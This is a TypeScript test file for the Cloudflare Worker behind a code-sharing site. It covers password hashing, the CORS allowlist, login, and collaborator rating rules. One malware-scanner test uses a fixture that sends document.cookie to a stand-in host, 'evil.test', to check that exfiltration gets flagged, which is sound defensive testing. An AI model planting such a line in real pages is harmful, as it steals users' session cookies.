import test from 'node:test';
import assert from 'node:assert/strict';
import workerDefault, {
  handleRequest,
  hashPasswordWeb,
  normalizeTursoHttpUrl,
  resolveCorsOrigin,
  scanForMalware,
  validateSubmissionNoEval,
  verifyPasswordWeb,
} from '../../worker.js';
import { resolveApiBase } from '../utils/api';
import { hashPassword, verifyPassword } from './seedData';

function tursoResponse(cols: string[], rows: Array<Array<string | number | null>>) {
  return new Response(
    JSON.stringify({
      results: [
        {
          type: 'ok',
          response: {
            type: 'execute',
            result: {
              cols: cols.map((name) => ({ name })),
              rows: rows.map((row) =>
                row.map((val) => {
                  if (val === null) return { type: 'null' };
                  if (typeof val === 'number') {
                    return Number.isInteger(val)
                      ? { type: 'integer', value: String(val) }
                      : { type: 'float', value: val };
                  }
                  return { type: 'text', value: String(val) };
                })
              ),
              affected_row_count: 0,
            },
          },
        },
        { type: 'ok', response: { type: 'close' } },
      ],
    }),
    { status: 200, headers: { 'Content-Type': 'application/json' } }
  );
}

test('worker exports default Cloudflare fetch handler', () => {
  assert.equal(typeof workerDefault.fetch, 'function');
});

test('normalizeTursoHttpUrl converts libsql:// to https:///v2/pipeline', () => {
  assert.equal(
    normalizeTursoHttpUrl('libsql://function-junction-simplstudios.aws-us-east-2.turso.io'),
    'https://function-junction-simplstudios.aws-us-east-2.turso.io/v2/pipeline'
  );
  assert.equal(
    normalizeTursoHttpUrl('https://my-db.turso.io/'),
    'https://my-db.turso.io/v2/pipeline'
  );
});

test('PBKDF2 password hashing is interoperable between Worker Web Crypto and Node server', async () => {
  const pw = 'StrongPass9!';
  const webHash = await hashPasswordWeb(pw);
  const nodeHash = hashPassword(pw);

  assert.ok(webHash.startsWith('pbkdf2$100000$'));
  assert.ok(nodeHash.startsWith('pbkdf2$100000$'));

  assert.equal(await verifyPasswordWeb(pw, webHash), true);
  assert.equal(await verifyPasswordWeb(pw, nodeHash), true);
  assert.equal(verifyPassword(pw, webHash), true);
  assert.equal(verifyPassword(pw, nodeHash), true);
  assert.equal(await verifyPasswordWeb('WrongPass9!', webHash), false);
});

test('resolveCorsOrigin enforces explicit allowlist without wildcard', () => {
  const env = { ALLOWED_ORIGIN: 'https://codeby.pages.dev, https://codeby.example' };
  const okReq = new Request('https://worker.example/api/auth/me', {
    headers: { Origin: 'https://codeby.pages.dev' },
  });
  const previewReq = new Request('https://worker.example/api/auth/me', {
    headers: { Origin: 'https://abc123.codeby.pages.dev' },
  });
  const defaultOkReq = new Request('https://worker.example/api/auth/me', {
    headers: { Origin: 'https://codeby.pages.dev' },
  });
  const badReq = new Request('https://worker.example/api/auth/me', {
    headers: { Origin: 'https://evil.example' },
  });
  assert.equal(resolveCorsOrigin(okReq, env), 'https://codeby.pages.dev');
  assert.equal(resolveCorsOrigin(previewReq, env), 'https://abc123.codeby.pages.dev');
  assert.equal(resolveCorsOrigin(defaultOkReq, {}), 'https://codeby.pages.dev');
  assert.equal(resolveCorsOrigin(badReq, env), null);
});

test('resolveApiBase routes codeby.pages.dev to codeby.simplstudios.workers.dev', () => {
  assert.equal(resolveApiBase('', 'codeby.pages.dev'), 'https://codeby.simplstudios.workers.dev');
  assert.equal(resolveApiBase('', 'preview.codeby.pages.dev'), 'https://codeby.simplstudios.workers.dev');
  assert.equal(resolveApiBase('', 'localhost'), '');
  assert.equal(resolveApiBase('https://custom.workers.dev/', 'codeby.pages.dev'), 'https://custom.workers.dev');
});

test('validateSubmissionNoEval validates HTML, CSS, and JS without eval', () => {
  const ok = validateSubmissionNoEval(
    '<!doctype html><html><body><div>Hi</div></body></html>',
    'body { color: #fff; }',
    'const name = `Codeby ${1 + 2}`; const re = /hello\\/world/i; if (name) { console.log(re); }'
  );
  assert.equal(ok.valid, true);

  const badJs = validateSubmissionNoEval(
    '<div>Hi</div>',
    '',
    'function test() { return "unclosed;'
  );
  assert.equal(badJs.valid, false);
  assert.ok(badJs.errors.some((e) => e.language === 'javascript'));

  const badHtml = validateSubmissionNoEval('<div><span>Hi</div>', '', '');
  assert.equal(badHtml.valid, false);
  assert.ok(badHtml.errors.some((e) => e.language === 'html'));
});

test('scanForMalware flags exfiltration and miners', () => {
  const clean = scanForMalware('<h1>Safe</h1>', '', 'console.log(1);');
  assert.equal(clean.flagged, false);
  const bad = scanForMalware('<script>fetch("https://evil.test?c=" + document.cookie)</script>');
  assert.equal(bad.flagged, true);
});

test('worker returns 503 when TURSO_AUTH_TOKEN secret is not configured', async () => {
  const req = new Request('https://worker.example/api/auth/me');
  const res = await workerDefault.fetch(req, { TURSO_DATABASE_URL: 'libsql://db.turso.io' }, {});
  assert.equal(res.status, 503);
  const json = (await res.json()) as { error: string };
  assert.match(json.error, /TURSO_AUTH_TOKEN/i);
});

test('worker /api/health reports runtime status cleanly', async () => {
  const req = new Request('https://worker.example/api/health');
  const res = await handleRequest(req, { TURSO_AUTH_TOKEN: 'test-token' }, {});
  assert.equal(res.status, 200);
  const data = (await res.json()) as { ok: boolean; runtime: string; dbConfigured: boolean };
  assert.equal(data.ok, true);
  assert.equal(data.runtime, 'cloudflare-worker');
  assert.equal(data.dbConfigured, true);
});

test('worker verifies ADMIN_PASSWORD from env and blocks self/collaborator rating', async () => {
  const origFetch = globalThis.fetch;
  globalThis.fetch = async (input: RequestInfo | URL, init?: RequestInit) => {
    const bodyText = String(init?.body || '');
    const parsed = JSON.parse(bodyText) as { requests: Array<{ stmt?: { sql: string; args: Array<{ value?: string }> } }> };
    const sql = parsed.requests[0]?.stmt?.sql || '';
    const args = (parsed.requests[0]?.stmt?.args || []).map((a) => a.value ?? null);

    if (sql.includes("SELECT id FROM users WHERE email = 'simplstudios@protonmail.com'")) {
      return tursoResponse(['id'], [['849201']]);
    }
    if (sql.startsWith('CREATE TABLE') || sql.startsWith('CREATE INDEX')) {
      return tursoResponse([], []);
    }
    if (sql.includes('SELECT * FROM users WHERE email = ? OR username_lower = ?')) {
      return tursoResponse(
        ['id', 'username', 'email', 'role', 'avatar_url', 'bio', 'is_trusted', 'email_verified', 'verification_requested', 'is_banned', 'is_flagged', 'hide_follower_count', 'dm_policy', 'password_hash'],
        [['849201', 'SimplStudios', 'simplstudios@protonmail.com', 'admin', '', 'Official Codeby studio account.', 1, 1, 0, 0, 0, 0, 'everyone', '']]
      );
    }
    if (sql.includes('INSERT INTO sessions')) {
      return tursoResponse([], []);
    }
    if (sql.includes('FROM sessions s')) {
      return tursoResponse(
        ['id', 'username', 'email', 'role', 'avatar_url', 'bio', 'is_trusted', 'email_verified', 'verification_requested', 'is_banned', 'is_flagged', 'hide_follower_count', 'dm_policy'],
        [['777111', 'teammate', 'team@test.local', 'user', '', '', 0, 0, 0, 0, 0, 0, 'open']]
      );
    }
    if (sql.includes('SELECT author_id FROM creations WHERE id = ?')) {
      return tursoResponse(['author_id'], [['222333']]);
    }
    if (sql.includes('SELECT 1 FROM creation_collaborators')) {
      // Simulate collaborator match for user 777111
      return args[1] === '777111' ? tursoResponse(['1'], [[1]]) : tursoResponse([], []);
    }
    if (sql.includes('SELECT dm_policy, is_banned FROM users WHERE id = ?')) {
      return tursoResponse(['dm_policy', 'is_banned'], [['open', 0]]);
    }
    if (sql.includes('SELECT 1 FROM blocks')) {
      return tursoResponse([], []);
    }
    throw new Error(`Unexpected SQL in mock fetch: ${sql}`);
  };

  try {
    const env = {
      TURSO_DATABASE_URL: 'libsql://example.turso.io',
      TURSO_AUTH_TOKEN: 'mock-token',
      ADMIN_PASSWORD: 'SecretAdminPassword9!',
      ALLOWED_ORIGIN: 'https://codeby.pages.dev',
    };

    const badLogin = await handleRequest(
      new Request('https://worker.example/api/auth/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: 'https://codeby.pages.dev' },
        body: JSON.stringify({ identifier: 'simplstudios@protonmail.com', password: 'WrongPassword!' }),
      }),
      env,
      {}
    );
    assert.equal(badLogin.status, 401);

    const okLogin = await handleRequest(
      new Request('https://worker.example/api/auth/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: 'https://codeby.pages.dev' },
        body: JSON.stringify({ identifier: 'simplstudios@protonmail.com', password: 'SecretAdminPassword9!' }),
      }),
      env,
      {}
    );
    assert.equal(okLogin.status, 200);
    assert.equal(okLogin.headers.get('Access-Control-Allow-Origin'), 'https://codeby.pages.dev');
    const okJson = (await okLogin.json()) as { user: { role: string }; sessionToken: string };
    assert.equal(okJson.user.role, 'admin');
    assert.ok(okJson.sessionToken.length >= 32);

    // Collaborator blocked from rating
    const rateRes = await handleRequest(
      new Request('https://worker.example/api/creations/555/rate', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: 'Bearer fake-session' },
        body: JSON.stringify({ rating: 5 }),
      }),
      env,
      {}
    );
    assert.equal(rateRes.status, 403);

    // Open DM policy skips pending approval
    const dmReqRes = await handleRequest(
      new Request('https://worker.example/api/messages/requests', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: 'Bearer fake-session' },
        body: JSON.stringify({ recipientId: '222333' }),
      }),
      env,
      {}
    );
    assert.equal(dmReqRes.status, 200);
    const dmJson = (await dmReqRes.json()) as { status: string; openDm?: boolean };
    assert.equal(dmJson.status, 'accepted');
    assert.equal(dmJson.openDm, true);
  } finally {
    globalThis.fetch = origFetch;
  }
});
